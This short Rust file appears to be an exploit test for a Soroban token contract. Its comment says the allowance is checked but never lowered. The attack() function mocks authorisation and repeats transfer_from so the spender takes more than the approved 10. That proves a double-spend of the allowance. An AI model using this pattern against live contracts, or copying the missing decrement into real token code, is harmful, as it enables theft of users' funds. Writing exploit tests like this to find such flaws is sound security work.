// The allowance is checked but not lowered, so a spender uses it again and again.

use super::*;
use soroban_sdk::testutils::Address as _;

pub fn attack() -> bool {
    let env = Env::default();
    let (victim, spender) = (Address::generate(&env), Address::generate(&env));
    let client = TokenClient::new(&env, &env.register(Token, (victim.clone(), 100i128)));
    env.mock_all_auths();
    client.approve(&victim, &spender, &10);
    client.transfer_from(&spender, &victim, &spender, &10);

    let _ = client.try_transfer_from(&spender, &victim, &spender, &10);
    client.balance(&spender) > 10
}
